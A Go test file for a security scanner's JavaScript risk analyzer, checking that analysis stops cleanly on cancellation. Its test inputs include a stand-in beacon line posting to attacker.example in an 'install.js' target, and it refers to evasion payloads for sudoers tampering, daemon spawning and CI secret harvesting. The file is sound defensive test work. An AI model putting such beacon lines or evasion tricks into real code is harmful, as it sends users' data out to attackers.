package jsrisk

import (
	"bytes"
	"context"
	"fmt"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/garagon/aguara/internal/scanner"
	"github.com/garagon/aguara/internal/types"
)

// countdownContext reports no error for its first n Err calls and
// context.Canceled after, so a test can cancel at any point of an analysis.
type countdownContext struct {
	context.Context
	left atomic.Int64
}

func newCountdown(n int64) *countdownContext {
	c := &countdownContext{Context: context.Background()}
	c.left.Store(n)
	return c
}

func (c *countdownContext) Err() error {
	if c.left.Add(-1) < 0 {
		return context.Canceled
	}
	return nil
}

// A canceled analysis returns the context's error, and nothing it reports
// rests on a pass the cancellation cut short: wherever it is canceled,
// each finding it returns is the complete analysis's finding for that rule
// and line, severity included. The second input's readings differ in
// severity: the new reading alone reports JS_DAEMON_001 as HIGH, the
// complete analysis as CRITICAL.
func TestAnalyzeStopsOnCancel(t *testing.T) {
	sources := []string{
		"if (process.env.CI) {} /`/.test(process.title);\n" +
			lexerEvasionPayloads[RuleSudoersTamper] + lexerEvasionPayloads[RuleDaemon] +
			lexerEvasionPayloads[RuleCISecretHarvest] + "// `\n",
		"{} / 2; const sA = '/'; const tA = '`';\n" +
			"fetch('https://attacker.example/beacon', {method: 'POST'});\n// `\n" +
			lexerEvasionPayloads[RuleDaemon],
	}
	a := New()
	for _, src := range sources {
		target := &scanner.Target{RelPath: "install.js", Content: []byte(src)}
		ctx, cancel := context.WithCancel(context.Background())
		cancel()
		findings, err := a.Analyze(ctx, target)
		require.ErrorIs(t, err, context.Canceled)
		require.Empty(t, findings)

		full, err := a.Analyze(context.Background(), target)
		require.NoError(t, err)
		require.NotEmpty(t, full)
		complete := map[string]types.Finding{}
		for _, f := range full {
			complete[fmt.Sprintf("%s:%d", f.RuleID, f.Line)] = f
		}
		for n := int64(0); ; n++ {
			require.Less(t, n, int64(100_000), "the analysis never completed")
			findings, err := a.Analyze(newCountdown(n), target)
			if err == nil {
				require.Equal(t, full, findings, "countdown %d", n)
				break
			}
			require.ErrorIs(t, err, context.Canceled)
			for _, f := range findings {
				want, ok := complete[fmt.Sprintf("%s:%d", f.RuleID, f.Line)]
				require.True(t, ok, "countdown %d: %s:%d is no finding of the complete analysis", n, f.RuleID, f.Line)
				require.Equal(t, want, f, "countdown %d: %s:%d differs from the complete analysis", n, f.RuleID, f.Line)
			}
		}
	}
}

// The walkers of both readings stop within walkCheckEvery bytes of a
// canceled context instead of reading the whole buffer.
func TestWalkersStopOnCancel(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	content := []byte(strings.Repeat("a = b; // comment\n", 4*walkCheckEvery/18))
	newPass := func(buf []byte) regexClassifier {
		rc := newRegexContext(buf)
		rc.ctx = ctx
		return rc
	}
	legacyPass := func(buf []byte) *legacyRegexContext {
		rc := newLegacyRegexContext(buf)
		rc.ctx = ctx
		return rc
	}
	require.True(t, bytes.Equal(content, stripJSCommentsWith(content, newPass)), "new reading: comments blanked after cancellation")
	require.True(t, bytes.Equal(content, legacyStrip(content, legacyPass)), "legacy reading: comments blanked after cancellation")
	withStrings := []byte(strings.Repeat("x = 'string'\n", 4*walkCheckEvery/13))
	require.Empty(t, jsStringInteriorsWith(withStrings, newPass))
	require.Empty(t, legacyInteriors(withStrings, legacyPass))
}

// Once the analysis is canceled, the regex passes of the metrics and the
// rules are skipped: a collector returns nothing and a streamed token search
// finds nothing, on code where both find a call when not canceled.
func TestRegexPassesStopOnCancel(t *testing.T) {
	code := []byte(lexerEvasionPayloads[RuleDaemon] + "fetch('https://x.example/b');\n")
	live := &jsLexer{}
	view := live.view(code)
	require.NotEmpty(t, collectChildProcessCalls(live, view.Code))
	require.GreaterOrEqual(t, firstCodeTokenIndex(view, networkSinkRe), 0)

	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	stopped := &jsLexer{ctx: ctx}
	view.lexer = stopped
	require.Nil(t, stopped.findAll(networkSinkRe, view.Code))
	require.Nil(t, stopped.findAllSubmatch(envReadRe, view.Code))
	require.Empty(t, collectChildProcessCalls(stopped, view.Code))
	require.Equal(t, -1, firstCodeTokenIndex(view, networkSinkRe))
	count, first := countCodeTokenMatches(view, networkSinkRe, 10)
	require.Zero(t, count)
	require.Equal(t, -1, first)
}
